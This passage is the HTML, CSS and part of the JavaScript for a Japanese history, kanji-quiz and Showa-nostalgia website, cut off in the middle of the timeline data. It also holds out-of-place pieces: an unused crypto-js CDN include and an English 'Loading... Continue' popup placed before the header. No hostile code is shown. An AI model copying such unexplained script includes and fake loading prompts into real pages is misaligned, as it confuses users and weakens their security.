
<!DOCTYPE html>
<html lang="ja">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>和の書斎 | 日本史年表・難読漢字・昭和ノスタルジー</title>
<meta name="description" content="日本の歴史年表、難読漢字クイズ、ことわざ・四字熟語クイズ、元号早見表、昭和ノスタルジーを一堂に集めた教養エンターテインメントサイト「和の書斎」。">
<link rel="preconnect" href="https://fonts.googleapis.com">
<script src="https://cdnjs.cloudflare.com/ajax/libs/crypto-js/4.2.0/crypto-js.min.js"></script>
<link rel="preconnect" href="https://fonts.gstatic.com" crossorigin>
<link href="https://fonts.googleapis.com/css2?family=Shippori+Mincho:wght@500;700;800&family=Zen+Kaku+Gothic+New:wght@400;500;700;900&display=swap" rel="stylesheet">



<style>
:root{
  --washi:#F7F1E3;
  --washi-deep:#EFE6D0;
  --card:#FFFDF6;
  --sumi:#262220;
  --sumi-soft:#544B42;
  --sumi-faint:#8A7F71;
  --aizome:#1F3F5C;
  --aizome-deep:#132B3F;
  --aizome-pale:#E7EEF1;
  --hiiro:#B0392A;
  --hiiro-deep:#8B2C20;
  --matsu:#3E6A50;
  --kincha:#9C7A2A;
  --border:#DCD0B4;
  --border-strong:#C7B98F;
  --shadow:0 8px 24px rgba(38,34,32,0.08);
  --shadow-lg:0 16px 40px rgba(38,34,32,0.14);
  --radius:4px;
  --maxw:1080px;
}
*{box-sizing:border-box;}
html{font-size:18px; scroll-behavior:smooth;}
html.fs-large{font-size:20px;}
html.fs-xlarge{font-size:23px;}
body{
  margin:0;
  background-color:var(--washi);
  background-image:
    radial-gradient(circle at 15% 20%, rgba(31,63,92,0.03), transparent 45%),
    radial-gradient(circle at 85% 75%, rgba(176,57,42,0.03), transparent 40%),
    repeating-linear-gradient(0deg, rgba(140,120,80,0.025) 0px, rgba(140,120,80,0.025) 1px, transparent 1px, transparent 3px);
  color:var(--sumi);
  font-family:'Zen Kaku Gothic New', 'Hiragino Kaku Gothic ProN', sans-serif;
  line-height:1.9;
  -webkit-font-smoothing:antialiased;
}
.font-mincho{font-family:'Shippori Mincho', serif;}
h1,h2,h3,h4{font-family:'Shippori Mincho', serif; color:var(--sumi); margin:0; font-weight:800; letter-spacing:.02em;}
p{margin:0 0 1em; color:var(--sumi-soft);}
a{color:var(--aizome);}
img{max-width:100%;}
.wrap{max-width:var(--maxw); margin:0 auto; padding:0 32px;}
button{font-family:inherit; cursor:pointer;}

/* ===== Skip link ===== */
.skip-link{position:absolute; left:-999px; top:0; background:var(--aizome); color:#fff; padding:12px 20px; z-index:999;}
.skip-link:focus{left:12px; top:12px;}

/* ===== Header / Nav ===== */
.site-header{
  position:sticky; top:0; z-index:100;
  background:rgba(247,241,227,0.96);
  backdrop-filter:blur(6px);
  border-bottom:1px solid var(--border);
}
.header-inner{max-width:var(--maxw); margin:0 auto; padding:14px 32px; display:flex; align-items:center; justify-content:space-between; gap:24px; flex-wrap:wrap;}
.brand{display:flex; align-items:baseline; gap:10px; text-decoration:none; color:var(--sumi);}
.brand-mark{
  display:inline-flex; align-items:center; justify-content:center;
  width:38px; height:38px; border:2.5px solid var(--hiiro); border-radius:50%;
  color:var(--hiiro); font-family:'Shippori Mincho',serif; font-weight:800; font-size:1.1rem;
  transform:rotate(-6deg);
}
.brand-text{font-family:'Shippori Mincho', serif; font-size:1.35rem; font-weight:800;}
.brand-sub{font-size:.72rem; color:var(--sumi-faint); letter-spacing:.15em;}
nav.main-nav{display:flex; flex-wrap:wrap; gap:4px 2px;}
nav.main-nav a{
  text-decoration:none; color:var(--sumi-soft); font-size:.92rem; font-weight:500;
  padding:9px 12px; border-radius:3px; white-space:nowrap;
}
nav.main-nav a:hover, nav.main-nav a.active{background:var(--aizome-pale); color:var(--aizome-deep);}
.fontctrl{display:flex; align-items:center; gap:6px; border-left:1px solid var(--border); padding-left:16px; margin-left:4px;}
.fontctrl span{font-size:.68rem; color:var(--sumi-faint); letter-spacing:.1em;}
.fontctrl button{
  width:32px; height:32px; border:1px solid var(--border-strong); background:var(--card); color:var(--sumi);
  border-radius:3px; font-weight:700; font-size:.85rem; line-height:1;
}
.fontctrl button.active, .fontctrl button:hover{background:var(--aizome); color:#fff; border-color:var(--aizome);}

/* ===== Hero ===== */
.hero{padding:76px 0 64px; position:relative; overflow:hidden;}
.hero .wrap{position:relative; z-index:1;}
.hero-eyebrow{
  display:inline-flex; align-items:center; gap:10px; font-size:.8rem; letter-spacing:.25em; color:var(--hiiro);
  font-weight:700; margin-bottom:22px;
}
.hero-eyebrow::before{content:''; width:26px; height:1px; background:var(--hiiro);}
.hero h1{font-size:clamp(2.1rem, 3.4vw, 3.1rem); line-height:1.45; margin-bottom:20px;}
.hero h1 em{font-style:normal; color:var(--aizome); border-bottom:3px solid var(--hiiro); padding-bottom:2px;}
.hero p.lead{font-size:1.12rem; max-width:640px; margin-bottom:34px;}
.hero-actions{display:flex; gap:14px; flex-wrap:wrap;}
.btn{
  display:inline-flex; align-items:center; gap:8px; padding:15px 30px; border-radius:3px; font-weight:700;
  font-size:1rem; text-decoration:none; border:2px solid transparent; transition:transform .15s ease, box-shadow .15s ease;
}
.btn:hover{transform:translateY(-2px);}
.btn-primary{background:var(--aizome); color:#fff; box-shadow:var(--shadow);}
.btn-primary:hover{background:var(--aizome-deep);}
.btn-outline{background:transparent; border-color:var(--sumi); color:var(--sumi);}
.btn-outline:hover{background:var(--sumi); color:var(--washi);}
.hero-stats{display:flex; gap:36px; margin-top:52px; flex-wrap:wrap;}
.hero-stat b{display:block; font-family:'Shippori Mincho',serif; font-size:1.9rem; color:var(--aizome);}
.hero-stat span{font-size:.82rem; color:var(--sumi-faint);}

/* ===== Section shell ===== */
section{padding:74px 0;}
section:nth-of-type(even){background:var(--washi-deep);}
.section-head{margin-bottom:44px; max-width:680px;}
.section-eyebrow{font-size:.78rem; letter-spacing:.22em; color:var(--hiiro); font-weight:700; display:block; margin-bottom:10px;}
.section-head h2{font-size:clamp(1.6rem,2.4vw,2.2rem); margin-bottom:14px;}
.section-head p{font-size:1.02rem;}
.divider{display:flex; align-items:center; gap:14px; margin:0 0 44px;}
.divider .seal-mini{width:22px; height:22px; border:2px solid var(--hiiro); border-radius:50%; flex:none;}
.divider .line{flex:1; height:1px; background:var(--border-strong);}

/* ===== History timeline ===== */
.timeline{border-left:2px solid var(--border-strong); margin-left:8px; padding-left:0;}
.era{position:relative; padding:0 0 0 34px; margin-bottom:2px;}
.era-btn{
  width:100%; text-align:left; background:transparent; border:none; padding:20px 0; display:flex; align-items:center; gap:18px;
  border-bottom:1px solid var(--border);
}
.era::before{
  content:''; position:absolute; left:-7px; top:30px; width:12px; height:12px; border-radius:50%;
  background:var(--washi); border:2.5px solid var(--aizome);
}
.era-num{font-family:'Shippori Mincho',serif; font-weight:700; color:var(--aizome); font-size:.95rem; width:34px; flex:none;}
.era-title{flex:1;}
.era-title b{font-family:'Shippori Mincho',serif; font-size:1.18rem; display:block;}
.era-title span{font-size:.85rem; color:var(--sumi-faint);}
.era-chevron{width:22px; height:22px; flex:none; color:var(--sumi-faint); transition:transform .2s ease;}
.era[data-open="true"] .era-chevron{transform:rotate(180deg);}
.era-body{max-height:0; overflow:hidden; transition:max-height .3s ease;}
.era[data-open="true"] .era-body{max-height:400px;}
.era-body-inner{padding:2px 0 26px 52px; max-width:640px;}
.era-tag{display:inline-block; font-size:.72rem; background:var(--aizome-pale); color:var(--aizome-deep); padding:4px 10px; border-radius:2px; margin-bottom:12px; font-weight:700; letter-spacing:.05em;}

/* ===== Era converter ===== */
.converter-card{background:var(--card); border:1px solid var(--border); border-radius:var(--radius); box-shadow:var(--shadow); padding:40px; margin-bottom:28px;}
.converter-grid{display:grid; grid-template-columns:1fr 1fr; gap:36px;}
@media(max-width:760px){.converter-grid{grid-template-columns:1fr;}}
.conv-block h3{font-size:1.05rem; margin-bottom:16px; display:flex; align-items:center; gap:8px;}
.conv-block h3 .idx{color:var(--hiiro);}
.field-row{display:flex; gap:10px; align-items:center; margin-bottom:14px; flex-wrap:wrap;}
select, input[type=number]{
  font-family:inherit; font-size:1rem; padding:12px 14px; border:1.5px solid var(--border-strong); border-radius:3px;
  background:#fff; color:var(--sumi);
}
input[type=number]{width:120px;}
.field-row label{font-size:.9rem; color:var(--sumi-soft);}
.conv-result{
  margin-top:10px; padding:16px 18px; background:var(--aizome-pale); border-left:4px solid var(--aizome);
  font-family:'Shippori Mincho',serif; font-size:1.15rem; color:var(--aizome-deep); min-height:1.4em;
}
.era-table{width:100%; border-collapse:collapse; margin-top:36px; font-size:.92rem;}
.era-table caption{text-align:left; font-family:'Shippori Mincho',serif; font-size:1.1rem; margin-bottom:14px; color:var(--sumi);}
.era-table th, .era-table td{padding:10px 14px; border-bottom:1px solid var(--border); text-align:left;}
.era-table th{color:var(--sumi-faint); font-weight:700; font-size:.78rem; letter-spacing:.08em;}

/* ===== Quiz ===== */
.quiz-tabs{display:flex; gap:10px; margin-bottom:32px; flex-wrap:wrap;}
.quiz-tab{
  padding:11px 22px; border:1.5px solid var(--border-strong); background:var(--card); border-radius:20px;
  font-weight:700; font-size:.9rem; color:var(--sumi-soft);
}
.quiz-tab.active{background:var(--aizome); border-color:var(--aizome); color:#fff;}
.quiz-card{
  background:var(--card); border:1px solid var(--border); border-radius:var(--radius); box-shadow:var(--shadow-lg);
  padding:44px; position:relative; overflow:hidden;
}
.quiz-progress-row{display:flex; justify-content:space-between; align-items:center; margin-bottom:26px; font-size:.85rem; color:var(--sumi-faint);}
.quiz-progress-bar{height:5px; background:var(--washi-deep); border-radius:3px; overflow:hidden; flex:1; margin:0 16px;}
.quiz-progress-fill{height:100%; background:var(--aizome); width:0%; transition:width .3s ease;}
.quiz-score{font-weight:700; color:var(--matsu);}
.quiz-question{font-size:1.5rem; font-family:'Shippori Mincho',serif; margin-bottom:30px; line-height:1.6;}
.quiz-question .kanji-hero{display:block; font-size:3.2rem; color:var(--sumi); margin-bottom:14px; letter-spacing:.05em;}
.quiz-choices{display:grid; grid-template-columns:1fr 1fr; gap:14px; margin-bottom:8px;}
@media(max-width:640px){.quiz-choices{grid-template-columns:1fr;}}
.choice-btn{
  text-align:left; padding:17px 20px; border:1.5px solid var(--border-strong); background:#fff; border-radius:3px;
  font-size:1.05rem; color:var(--sumi); transition:all .15s ease;
}
.choice-btn:hover:not(:disabled){border-color:var(--aizome); background:var(--aizome-pale);}
.choice-btn:disabled{cursor:default;}
.choice-btn.correct{border-color:var(--matsu); background:#EAF2EC; color:var(--matsu); font-weight:700;}
.choice-btn.wrong{border-color:var(--hiiro); background:#FBECE9; color:var(--hiiro-deep); font-weight:700;}
.quiz-feedback{margin-top:22px; padding:20px 24px; border-radius:3px; display:none; position:relative;}
.quiz-feedback.show{display:block;}
.quiz-feedback.is-correct{background:#EAF2EC; border-left:4px solid var(--matsu);}
.quiz-feedback.is-wrong{background:#FBECE9; border-left:4px solid var(--hiiro);}
.quiz-feedback p{margin:0; color:var(--sumi);}
.quiz-footer{display:flex; justify-content:space-between; align-items:center; margin-top:28px;}
.hint-btn{background:none; border:1px solid var(--border-strong); color:var(--sumi-soft); padding:9px 16px; border-radius:20px; font-size:.85rem;}
.hint-btn:hover{border-color:var(--aizome); color:var(--aizome);}
.next-btn{background:var(--sumi); color:#fff; padding:13px 30px; border:none; border-radius:3px; font-weight:700; visibility:hidden;}
.next-btn.show{visibility:visible;}
.next-btn:hover{background:var(--aizome-deep);}
.quiz-done{text-align:center; padding:20px 0;}
.quiz-done h3{font-size:1.6rem; margin-bottom:12px;}
.quiz-done .final-score{font-size:2.6rem; color:var(--aizome); font-family:'Shippori Mincho',serif; margin:14px 0;}
.retry-btn{margin-top:18px; background:var(--aizome); color:#fff; border:none; padding:13px 30px; border-radius:3px; font-weight:700;}

/* Hanko stamp */
.hanko{
  position:absolute; top:36px; right:40px; width:78px; height:78px; border-radius:50%;
  border:3px solid var(--hiiro); color:var(--hiiro); display:flex; align-items:center; justify-content:center;
  font-family:'Shippori Mincho',serif; font-weight:800; font-size:1.25rem; letter-spacing:.05em;
  transform:rotate(-12deg) scale(0);
  opacity:0; pointer-events:none;
  box-shadow:inset 0 0 0 2px rgba(176,57,42,0.15);
}
.hanko.stamp{animation:stampIn .4s cubic-bezier(.2,1.6,.4,1) forwards;}
@keyframes stampIn{
  0%{opacity:0; transform:rotate(-12deg) scale(2.4);}
  60%{opacity:1; transform:rotate(-12deg) scale(0.92);}
  100%{opacity:1; transform:rotate(-12deg) scale(1);}
}

/* ===== Showa grid ===== */
.showa-grid{display:grid; grid-template-columns:repeat(3,1fr); gap:24px;}
@media(max-width:900px){.showa-grid{grid-template-columns:repeat(2,1fr);}}
@media(max-width:620px){.showa-grid{grid-template-columns:1fr;}}
.showa-card{
  background:var(--card); border:1px solid var(--border); border-radius:var(--radius); padding:28px; box-shadow:var(--shadow);
  display:flex; flex-direction:column; gap:12px; cursor:pointer; transition:transform .15s ease, box-shadow .15s ease;
}
.showa-card:hover{transform:translateY(-4px); box-shadow:var(--shadow-lg);}
.showa-tag{font-size:.72rem; color:var(--kincha); font-weight:700; letter-spacing:.1em;}
.showa-card h3{font-size:1.15rem;}
.showa-card p{font-size:.92rem; margin:0; max-height:0; overflow:hidden; transition:max-height .3s ease;}
.showa-card.open p{max-height:220px; margin-top:2px;}
.showa-more{font-size:.82rem; color:var(--aizome); font-weight:700;}

/* ===== Daily question ===== */
.daily-card{
  background:var(--aizome-deep); color:#fff; border-radius:var(--radius); padding:44px; display:flex; gap:36px; align-items:center;
  box-shadow:var(--shadow-lg); flex-wrap:wrap;
}
.daily-card .seal-mini{border-color:#fff;}
.daily-left{flex:1; min-width:260px;}
.daily-left .section-eyebrow{color:#E4B49E;}
.daily-left h2{color:#fff; margin-bottom:14px;}
.daily-date{font-size:.85rem; color:#C9D6DE; margin-bottom:20px;}
.daily-right{flex:1; min-width:280px; background:rgba(255,255,255,0.06); border:1px solid rgba(255,255,255,0.18); border-radius:3px; padding:28px;}
.daily-right .quiz-question{color:#fff; font-size:1.3rem;}
.daily-right .choice-btn{background:rgba(255,255,255,0.05); border-color:rgba(255,255,255,0.28); color:#fff;}
.daily-right .choice-btn:hover:not(:disabled){background:rgba(255,255,255,0.14);}
.daily-right .choice-btn.correct{background:rgba(94,168,124,0.28); border-color:#8FD1A8; color:#fff;}
.daily-right .choice-btn.wrong{background:rgba(219,110,92,0.28); border-color:#E39284; color:#fff;}
.daily-right .quiz-feedback.is-correct, .daily-right .quiz-feedback.is-wrong{background:rgba(255,255,255,0.08); color:#fff;}
.daily-right .quiz-feedback p{color:#fff;}

/* ===== My page ===== */
.mypage-grid{display:grid; grid-template-columns:2fr 1fr; gap:28px;}
@media(max-width:800px){.mypage-grid{grid-template-columns:1fr;}}
.stat-cards{display:grid; grid-template-columns:repeat(2,1fr); gap:18px;}
.stat-card{background:var(--card); border:1px solid var(--border); border-radius:var(--radius); padding:24px; box-shadow:var(--shadow);}
.stat-card .num{font-family:'Shippori Mincho',serif; font-size:2.1rem; color:var(--aizome); display:block;}
.stat-card .lbl{font-size:.82rem; color:var(--sumi-faint);}
.title-card{background:var(--card); border:1px solid var(--border); border-radius:var(--radius); padding:30px; box-shadow:var(--shadow); text-align:center;}
.title-card .seal-mini{width:56px; height:56px; margin:0 auto 16px; border-width:3px;}
.title-card .title-name{font-family:'Shippori Mincho',serif; font-size:1.5rem; color:var(--hiiro); margin-bottom:8px;}
.title-card p{font-size:.85rem;}
.reset-link{font-size:.82rem; color:var(--sumi-faint); text-decoration:underline; background:none; border:none; margin-top:10px;}

/* ===== Legal ===== */
.legal-accordion .legal-item{border-bottom:1px solid var(--border);}
.legal-q{
  width:100%; text-align:left; background:none; border:none; padding:22px 0; display:flex; justify-content:space-between; align-items:center;
  font-family:'Shippori Mincho',serif; font-size:1.1rem; color:var(--sumi);
}
.legal-q .chevron{transition:transform .2s ease; color:var(--sumi-faint);}
.legal-item[data-open="true"] .chevron{transform:rotate(180deg);}
.legal-a{max-height:0; overflow:hidden; transition:max-height .35s ease;}
.legal-item[data-open="true"] .legal-a{max-height:1200px;}
.legal-a-inner{padding:0 0 26px; max-width:760px; font-size:.94rem;}
.legal-a-inner h4{font-size:.95rem; margin:16px 0 6px; color:var(--sumi);}
.legal-a-inner ul{padding-left:20px; color:var(--sumi-soft);}

/* ===== Footer ===== */
footer{background:var(--sumi); color:#D8CFC2; padding:52px 0 32px;}
footer .wrap{display:flex; justify-content:space-between; gap:24px; flex-wrap:wrap; align-items:flex-start;}
footer .f-brand{font-family:'Shippori Mincho',serif; font-size:1.2rem; color:#fff; margin-bottom:10px;}
footer nav{display:flex; flex-direction:column; gap:8px;}
footer nav a{color:#B8AF9F; text-decoration:none; font-size:.9rem;}
footer nav a:hover{color:#fff;}
.footer-bottom{max-width:var(--maxw); margin:36px auto 0; padding:20px 32px 0; border-top:1px solid rgba(255,255,255,0.12); font-size:.78rem; color:#9A9082; display:flex; justify-content:space-between; flex-wrap:wrap; gap:8px;}

/* ===== Back to top ===== */
.to-top{
  position:fixed; right:28px; bottom:28px; width:52px; height:52px; border-radius:50%; background:var(--aizome); color:#fff;
  border:none; display:flex; align-items:center; justify-content:center; box-shadow:var(--shadow-lg); opacity:0; pointer-events:none;
  transition:opacity .25s ease, transform .15s ease; z-index:90;
}
.to-top.show{opacity:1; pointer-events:auto;}
.to-top:hover{transform:translateY(-3px);}

.visually-hidden{position:absolute; width:1px; height:1px; overflow:hidden; clip:rect(0,0,0,0);}
</style>
</head>
<body>

<div class="popup" id="customPopup">
    <div class="popup-content">
      <img src="" alt="Loading..." class="loading-gif">
      <p>Loading... Please wait.</p>
      <div class="buttons">
        <button id="cancelBtn" type="button">Cancel</button>
        <button id="continueBtn" type="button">Continue</button>
      </div>
    </div>
  </div>
  
  
<div id="shop">
<a href="#main" class="skip-link">本文へスキップ</a>

<header class="site-header">
  <div class="header-inner">
    <a href="#hero" class="brand">
      <span class="brand-mark">和</span>
      <span>
        <span class="brand-text">和の書斎</span><br>
        <span class="brand-sub">WA NO SHOSAI</span>
      </span>
    </a>
    <nav class="main-nav" id="mainNav" aria-label="主要メニュー">
      <a href="#history">日本史年表</a>
      <a href="#converter">元号早見表</a>
      <a href="#kanji">難読漢字</a>
      <a href="#kotowaza">ことわざ</a>
      <a href="#showa">昭和の思い出</a>
      <a href="#daily">今日の一問</a>
      <a href="#mypage">マイページ</a>
      <a href="#legal">規約・方針</a>
    </nav>
    <div class="fontctrl" role="group" aria-label="文字サイズ変更">
      <span>文字サイズ</span>
      <button type="button" data-fs="normal" class="active" aria-label="標準サイズ">A</button>
      <button type="button" data-fs="large" aria-label="大きいサイズ">A+</button>
      <button type="button" data-fs="xlarge" aria-label="最大サイズ">A++</button>
    </div>
  </div>
</header>

<main id="main">

<!-- ============ HERO ============ -->
<section class="hero" id="hero">
  <div class="wrap">
    <span class="hero-eyebrow">デスクトップ特化・教養エンターテインメント</span>
    <h1>日本の美と言葉の深淵へ。<br><em>読んで、解いて、思い出す。</em></h1>
    <p class="lead">日本史の年表めぐりから難読漢字・ことわざクイズ、元号早見表、そして懐かしき昭和の記憶まで。じっくり腰を据えて楽しめる、大人のための日本文化サイトです。</p>
    <div class="hero-actions">
      <a href="#kanji" class="btn btn-primary">難読漢字クイズを始める</a>
      <a href="#history" class="btn btn-outline">日本史年表を見る</a>
    </div>
    <div class="hero-stats">
      <div class="hero-stat"><b>16</b><span>時代を網羅した日本史年表</span></div>
      <div class="hero-stat"><b>60問+</b><span>難読漢字・ことわざ問題</span></div>
      <div class="hero-stat"><b>8</b><span>昭和ノスタルジー特集</span></div>
    </div>
  </div>
</section>

<!-- ============ HISTORY ============ -->
<section id="history">
  <div class="wrap">
    <div class="section-head">
      <span class="section-eyebrow">日本史年表</span>
      <h2>縄文から令和まで、十六の時代をたどる</h2>
      <p>各時代の見出しをクリックすると、その時代の特徴が展開されます。ゆっくりと、お好きな時代からご覧ください。</p>
    </div>
    <div class="timeline" id="timeline"></div>
  </div>
</section>

<!-- ============ ERA CONVERTER ============ -->
<section id="converter">
  <div class="wrap">
    <div class="section-head">
      <span class="section-eyebrow">元号早見表・西暦変換ツール</span>
      <h2>西暦と和暦、その場で変換</h2>
      <p>「あの年は昭和何年だったか」「平成10年は西暦何年か」——よくある疑問をすぐに解決します。</p>
    </div>

    <div class="converter-card">
      <div class="converter-grid">
        <div class="conv-block">
          <h3><span class="idx">01</span> 西暦 → 和暦</h3>
          <div class="field-row">
            <label for="westInput">西暦</label>
            <input type="number" id="westInput" placeholder="例: 1975" min="1868" max="2100">
            <span>年</span>
          </div>
          <div class="conv-result" id="westResult">西暦を入力してください</div>
        </div>
        <div class="conv-block">
          <h3><span class="idx">02</span> 和暦 → 西暦</h3>
          <div class="field-row">
            <select id="eraSelect" aria-label="元号を選択">
              <option value="令和">令和</option>
              <option value="平成">平成</option>
              <option value="昭和" selected>昭和</option>
              <option value="大正">大正</option>
              <option value="明治">明治</option>
            </select>
            <input type="number" id="eraInput" placeholder="例: 50" min="1" max="65">
            <span>年</span>
          </div>
          <div class="conv-result" id="eraResult">元号と年数を入力してください</div>
        </div>
      </div>

      <table class="era-table">
        <caption>元号早見表（各元号 主要年）</caption>
        <thead><tr><th>元号</th><th>元年（西暦）</th><th>10年</th><th>30年</th><th>最終年</th></tr></thead>
        <tbody id="eraTableBody"></tbody>
      </table>
    </div>
  </div>
</section>

<!-- ============ KANJI QUIZ ============ -->
<section id="kanji">
  <div class="wrap">
    <div class="section-head">
      <span class="section-eyebrow">難読漢字クイズ</span>
      <h2>知的探求心を刺激する、大人の漢字クイズ</h2>
      <p>初級・中級・上級の3段階。正解すると印（はんこ）が押されます。まずは初級からどうぞ。</p>
    </div>
    <div class="quiz-tabs" id="kanjiTabs">
      <button class="quiz-tab active" data-level="0">初級</button>
      <button class="quiz-tab" data-level="1">中級</button>
      <button class="quiz-tab" data-level="2">上級</button>
    </div>
    <div id="kanjiQuizMount"></div>
  </div>
</section>

<!-- ============ KOTOWAZA QUIZ ============ -->
<section id="kotowaza">
  <div class="wrap">
    <div class="section-head">
      <span class="section-eyebrow">ことわざ・四字熟語クイズ</span>
      <h2>先人の知恵を、あらためて味わう</h2>
      <p>日頃なにげなく使うことわざや四字熟語。正しい意味を選んでみましょう。</p>
    </div>
    <div id="kotowazaQuizMount"></div>
  </div>
</section>

<!-- ============ SHOWA ============ -->
<section id="showa">
  <div class="wrap">
    <div class="section-head">
      <span class="section-eyebrow">昭和ノスタルジー（1926–1989）</span>
      <h2>あの頃の暮らしを、もう一度</h2>
      <p>カードをクリックすると詳しい解説が開きます。懐かしい記憶を辿ってみてください。</p>
    </div>
    <div class="showa-grid" id="showaGrid"></div>
  </div>
</section>

<!-- ============ DAILY QUESTION ============ -->
<section id="daily">
  <div class="wrap">
    <div class="daily-card">
      <div class="daily-left">
        <span class="section-eyebrow">今日の一問</span>
        <h2>毎日ひとつ、新しい発見を</h2>
        <p class="daily-date" id="dailyDate"></p>
        <p style="color:#C9D6DE;">日替わりで日本史・漢字・ことわざの中から一問出題します。日課として、ぜひ毎日お立ち寄りください。</p>
      </div>
      <div class="daily-right" id="dailyMount"></div>
    </div>
  </div>
</section>

<!-- ============ MY PAGE ============ -->
<section id="mypage">
  <div class="wrap">
    <div class="section-head">
      <span class="section-eyebrow">マイページ</span>
      <h2>あなたの成績</h2>
      <p>これまでの回答状況をこの端末に記録しています。他の方には共有されません。</p>
    </div>
    <div class="mypage-grid">
      <div class="stat-cards" id="statCards"></div>
      <div class="title-card">
        <div class="seal-mini" style="margin:0 auto 16px; border:3px solid var(--hiiro); border-radius:50%; width:56px; height:56px;"></div>
        <div class="title-name" id="userTitle">初心者</div>
        <p id="userTitleDesc">クイズに挑戦して称号を集めましょう。</p>
        <button class="reset-link" id="resetStats" type="button">成績をリセットする</button>
      </div>
    </div>
  </div>
</section>

<!-- ============ LEGAL ============ -->
<section id="legal">
  <div class="wrap">
    <div class="section-head">
      <span class="section-eyebrow">規約・方針</span>
      <h2>ポリシー・免責事項</h2>
      <p>安心してご利用いただくための各種方針です。項目をクリックすると詳細が表示されます。</p>
    </div>
    <div class="legal-accordion" id="legalAccordion"></div>
  </div>
</section>

</main>

<footer>
  <div class="wrap">
    <div>
      <div class="f-brand">和の書斎</div>
      <p style="color:#9A9082; max-width:320px; font-size:.88rem;">日本史・難読漢字・昭和ノスタルジーを一堂に集めた、大人のための教養エンターテインメントサイトです。</p>
    </div>
    <nav aria-label="フッターメニュー">
      <a href="#history">日本史年表</a>
      <a href="#kanji">難読漢字クイズ</a>
      <a href="#showa">昭和ノスタルジー</a>
      <a href="#legal">規約・方針</a>
    </nav>
  </div>
  <div class="footer-bottom">
    <span>© 2026 和の書斎 All Rights Reserved.</span>
    <span>本サイトは教育・娯楽目的の情報提供サイトです。</span>
  </div>
</footer>

<button class="to-top" id="toTop" aria-label="ページの先頭へ戻る">↑</button>





<script>
(function(){
"use strict";

/* ============================================================
   0. Font size control
============================================================ */
(function(){
  var html = document.documentElement;
  var saved = localStorage.getItem('wns_fontsize');
  var buttons = document.querySelectorAll('.fontctrl button');
  function apply(mode){
    html.classList.remove('fs-large','fs-xlarge');
    if(mode==='large') html.classList.add('fs-large');
    if(mode==='xlarge') html.classList.add('fs-xlarge');
    buttons.forEach(function(b){ b.classList.toggle('active', b.dataset.fs===mode); });
    localStorage.setItem('wns_fontsize', mode);
  }
  buttons.forEach(function(b){
    b.addEventListener('click', function(){ apply(b.dataset.fs); });
  });
  apply(saved || 'normal');
})();

/* ============================================================
   1. Nav active-state + back to top
============================================================ */
(function(){
  var links = document.querySelectorAll('#mainNav a');
  var sections = Array.prototype.slice.call(document.querySelectorAll('main section, .hero'));
  var toTop = document.getElementById('toTop');

  function onScroll(){
    var y = window.scrollY + 140;
    var current = null;
    sections.forEach(function(s){
      if(s.offsetTop <= y) current = s.id;
    });
    links.forEach(function(l){
      l.classList.toggle('active', l.getAttribute('href') === '#'+current);
    });
    toTop.classList.toggle('show', window.scrollY > 700);
  }
  window.addEventListener('scroll', onScroll, {passive:true});
  onScroll();
  toTop.addEventListener('click', function(){ window.scrollTo({top:0, behavior:'smooth'}); });
})();

/* ============================================================
   2. History timeline data + render
============================================================ */
var eras = [
  {n:'01', name:'縄文時代', years:'紀元前14,000年頃 – 紀元前300年頃', tag:'狩猟採集の時代', text:'土器や竪穴住居に代表される、長期にわたる狩猟採集社会。縄目模様の縄文土器が特徴的で、自然と共生する精神文化が育まれました。'},
  {n:'02', name:'弥生時代', years:'紀元前300年頃 – 300年頃', tag:'稲作の始まり', text:'大陸から稲作や金属器（青銅器・鉄器）が伝わり、定住農耕社会が形成された時代。集落間の争いから、後のクニ（小国家）の萌芽が生まれました。'},
  {n:'03', name:'古墳時代', years:'300年頃 – 538年', tag:'ヤマト政権の成立', text:'前方後円墳に象徴される巨大古墳が各地に築かれた時代。ヤマト政権による国内統一が進み、豪族たちの力の誇示として古墳が造営されました。'},
  {n:'04', name:'飛鳥時代', years:'538年 – 710年', tag:'仏教伝来と律令国家', text:'仏教が公式に伝来し、聖徳太子による十七条憲法や冠位十二階が制定された時代。大化の改新を経て、中央集権的な律令国家の基礎が築かれました。'},
  {n:'05', name:'奈良時代', years:'710年 – 794年', tag:'平城京と天平文化', text:'平城京に都が置かれた時代。『古事記』『日本書紀』が編纂され、東大寺大仏の造立など、仏教文化が花開いた「天平文化」が栄えました。'},
  {n:'06', name:'平安時代', years:'794年 – 1185年', tag:'貴族文化の爛熟', text:'平安京遷都から始まる約400年間。摂関政治のもと、『源氏物語』や『枕草子』に代表される国風文化（かな文学）が花開きました。'},
  {n:'07', name:'鎌倉時代', years:'1185年 – 1333年', tag:'武家政権の誕生', text:'源頼朝が鎌倉幕府を開き、日本初の本格的な武家政権が誕生。御恩と奉公による主従関係を軸に、武士が政治の実権を握るようになりました。'},
  {n:'08', name:'室町時代', years:'1336年 – 1573年', tag:'下剋上と伝統文化', text:'足利氏による幕府の時代。金閣・銀閣に象徴される北山・東山文化が花開く一方、応仁の乱以降は下剋上の風潮が広がり、戦国時代へと続きます。'},
  {n:'09', name:'戦国時代', years:'1467年 – 1603年', tag:'群雄割拠の動乱期', text:'応仁の乱を起点に、全国の戦国大名が領土拡大を競った時代。織田信長・豊臣秀吉・徳川家康ら三英傑の台頭により、中世の混乱が近世の統合へと収束していきました。'},
  {n:'10', name:'安土桃山時代', years:'1573年 – 1603年', tag:'天下統一と豪壮文化', text:'織田信長・豊臣秀吉による天下統一が進んだ時代。壮麗な城郭建築や狩野派の障壁画に代表される、豪華絢爛な桃山文化が生まれました。'},
  {n:'11', name:'江戸時代', years:'1603年 – 1867年', tag:'幕藩体制と泰平の世', text:'徳川将軍家が統治した約260年間の平和な時代。鎖国政策のもと、浮世絵・歌舞伎・和算など独自の町人文化・学問が高度に発展しました。'},
  {n:'12', name:'明治時代', years:'1868年 – 1912年', tag:'文明開化と近代国家', text:'大政奉還を経て日本が急速な近代化を成し遂げた変革期。廃藩置県や憲法発布により、封建社会からアジア初の近代的立憲国家へと生まれ変わりました。'},
  {n:'13', name:'大正時代', years:'1912年 – 1926年', tag:'大正デモクラシー', text:'政党政治や普通選挙運動が進んだ、自由な気風の時代。都市部では洋装やカフェ文化が広がり、文学・芸術も大きく花開きました。'},
  {n:'14', name:'昭和時代', years:'1926年 – 1989年', tag:'激動と高度経済成長', text:'戦争と復興、そして高度経済成長を経験した64年間。三種の神器の普及や東京オリンピック（1964年）、大阪万博（1970年）など、暮らしが大きく変わりました。'},
